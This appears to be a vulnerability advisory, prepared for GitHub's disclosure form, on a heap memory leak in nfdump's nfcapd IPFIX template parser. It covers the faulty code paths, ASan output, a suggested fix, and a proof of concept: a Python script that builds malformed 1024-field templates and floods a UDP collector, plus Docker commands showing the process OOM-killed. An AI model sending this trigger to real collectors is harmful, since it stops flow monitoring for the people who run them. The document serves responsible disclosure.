# Advisory: nfcapd IPFIX template parser memory leak

提交到 <https://github.com/phaag/nfdump/security/advisories> 的内容。五个字段按表单顺序排列，
字段正文即下面各段落中的文本，可直接复制到对应输入框。

CVSS 3.1：`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`（基础分 7.5）。

---

### Summary

A single unauthenticated UDP datagram makes nfcapd leak 24 KiB of heap memory. Repeating it
grows the collector's memory without bound until the OOM killer terminates the process and
flow collection stops. Affects nfdump 1.7.10 (Debian sid package nfdump 1.7.10-1) and
upstream master, where it is still present.

### Details

nfcapd parses IPFIX Template Sets in Process_ipfix_template_add() in src/netflow/ipfix.c.
For every template record it allocates a sequence table:

```c
sequence_t *sequenceTable = (sequence_t *)malloc((count + 4) * sizeof(sequence_t));
```

The table is normally handed over to SetupSequencer() and released with the template. The
length check for elements with the enterprise bit set returns before that hand over:

```c
if (Enterprise) {
    size_required += 4;               // every enterprise element needs 4 more bytes
    if (size_left < size_required) {
        LogError(...);
        dbg_printf(...);
        return;                        // sequenceTable is not freed
    }
    ...
}
```

The two length checks before the allocation return before the table exists, only the check
inside the field loop leaves it allocated. Allocation at src/netflow/ipfix.c:880, leaking
return at src/netflow/ipfix.c:909. In v1.7.10 the same code is at src/netflow/ipfix.c:848
and :878.

The leaked size follows the field count of the template, which is limited by
MAX_TEMPLATE_FIELDS (1024):

```text
(count + 4) * sizeof(sequence_t) = (1024 + 4) * 24 = 24672 bytes per datagram
```

A template with 1024 fields where the last field descriptor carries the enterprise bit
(0x8000 | type) and the Template Set ends right after that descriptor triggers the early
return: the size left after the template header is exactly 4 * count bytes, so the check
before the allocation passes, while size_required becomes 4 * count + 4 for the enterprise
element and exceeds it. The template is never installed, the collector logs "Not enough data
for template elements! required: 4100, left: 4096" for every datagram and keeps running.

The same pattern exists in Process_ipfix_option_templates() in the same file, where the
leaked object is an optionTemplate_t: allocation at src/netflow/ipfix.c:1059, leaking
return at src/netflow/ipfix.c:1115, and :1013 / :1069 in v1.7.10, 72 bytes
(sizeof(optionTemplate_t)) per trigger.

Confirmed with an AddressSanitizer build of master, five trigger datagrams:

```text
Direct leak of 123360 byte(s) in 5 object(s) allocated from:
    #0 malloc
    #1 Process_ipfix_template_add /src/src/netflow/ipfix.c:880
    #2 Process_ipfix_templates      /src/src/netflow/ipfix.c:800
    #3 Process_IPFIX                /src/src/netflow/ipfix.c:2178
    #4 run                         /src/src/nfcapd/nfcapd.c:458
```

123360 / 5 = 24672 bytes per datagram.

GHSA-7rq7-vj35-pw96 (CVE-2026-94555) covers a different defect in the same function: a
zero-length template element is accepted, the template is installed, and the data path
then loops in Process_ipfix_data(). Here the template is never installed and the defect is
in the template parser.

Fix: free the allocated objects before those two returns.

### Proof of concept

Target: official Debian sid package nfdump 1.7.10-1 (dpkg-query -W nfdump -> nfdump
1.7.10-1), collector started as nfcapd -p 9995 -w /data. The default flow source model
accepts datagrams from any source address, so no exporter setup and no spoofing is needed.

Dockerfile:

```dockerfile
FROM debian:sid

RUN apt-get update \
 && apt-get install -y --no-install-recommends nfdump=1.7.10-1 python3-minimal \
 && rm -rf /var/lib/apt/lists/* \
 && mkdir -p /data

RUN dpkg-query -W nfdump

EXPOSE 9995/udp
CMD ["nfcapd", "-p", "9995", "-w", "/data"]
```

Trigger:

```python
#!/usr/bin/env python3
import socket
import struct
import sys
import time

MAX_TEMPLATE_FIELDS = 1024
TEMPLATE_SET_ID = 2
TEMPLATE_ID = 300
ELEMENT_SOURCE_IPV4 = 8


def packet(fields=MAX_TEMPLATE_FIELDS):
    template = struct.pack("!HH", TEMPLATE_ID, fields)
    for i in range(fields):
        element_type = ELEMENT_SOURCE_IPV4
        if i == fields - 1:
            # enterprise bit set: the collector expects 4 more bytes (the
            # enterprise number) which the truncated set does not contain
            element_type |= 0x8000
        template += struct.pack("!HH", element_type, 4)
    body = struct.pack("!HH", TEMPLATE_SET_ID, len(template) + 4) + template
    header = struct.pack("!HHIII", 10, len(body) + 16, 0, 1, 1)
    return header + body


host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 9995
count = int(sys.argv[3]) if len(sys.argv) > 3 else 1
data = packet()
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
for i in range(count):
    sock.sendto(data, (host, port))
    if i % 100 == 99:
        # a burst larger than the receive socket buffer is dropped by the
        # kernel and would not reach the collector
        time.sleep(0.002)
print("sent %d datagram(s) of %d bytes to %s:%d" % (count, len(data), host, port))
```

Run:

```console
$ docker build -t nfdump-poc2 .
$ docker run -d --name nfcapd --memory=64m -p 9995:9995/udp nfdump-poc2
$ docker cp exp.py nfcapd:/tmp/exp.py
$ docker exec nfcapd python3 /tmp/exp.py 127.0.0.1 9995 50000
$ docker inspect -f '{{.State.ExitCode}}' nfcapd
137
$ docker inspect -f '{{.State.OOMKilled}}' nfcapd
true
```

Expected result: the collector is killed by the OOM killer while it processes the datagrams.
The container exits with 137 and State.OOMKilled is true. The sender runs in the same
memory cgroup and is killed together with the collector, so its output line may be missing.
The collector log shows the rejected template for every datagram:

```text
Process_ipfix: [1] Not enough data for template elements! required: 4100, left: 4096
```

Without the memory limit the resident memory of the collector grows linearly:

```text
nfcapd RSS before: 2512 kB
nfcapd RSS after  100000 datagrams: 349596 kB
nfcapd RSS after  200000 datagrams: 648092 kB
nfcapd RSS after  300000 datagrams: 948592 kB
nfcapd RSS after  400000 datagrams: 1248200 kB
nfcapd RSS after  500000 datagrams: 1502144 kB
```

### Impact

Type: CWE-401 memory leak, leading to CWE-400 uncontrolled resource consumption. Remote
denial of service, availability only.

Who is impacted: deployments that run nfcapd and accept IPFIX traffic. With the default
flow source model (nfcapd -w <dir>) the collector parses datagrams from any source
address, so any host that can reach the UDP port can trigger the leak. With a fixed source
list (-n Ident,IP,dir) the datagram has to come from, or spoof, one of the configured
exporters.

What happens: each datagram leaks 24 KiB of heap memory that is never reclaimed. Repeating
the datagram exhausts the memory of the collector, the OOM killer terminates nfcapd and flow
collection and statistics stop. Debian's nfdump@.service uses Restart=no, so the collector
does not restart on its own. Flow data of the affected interval is lost.
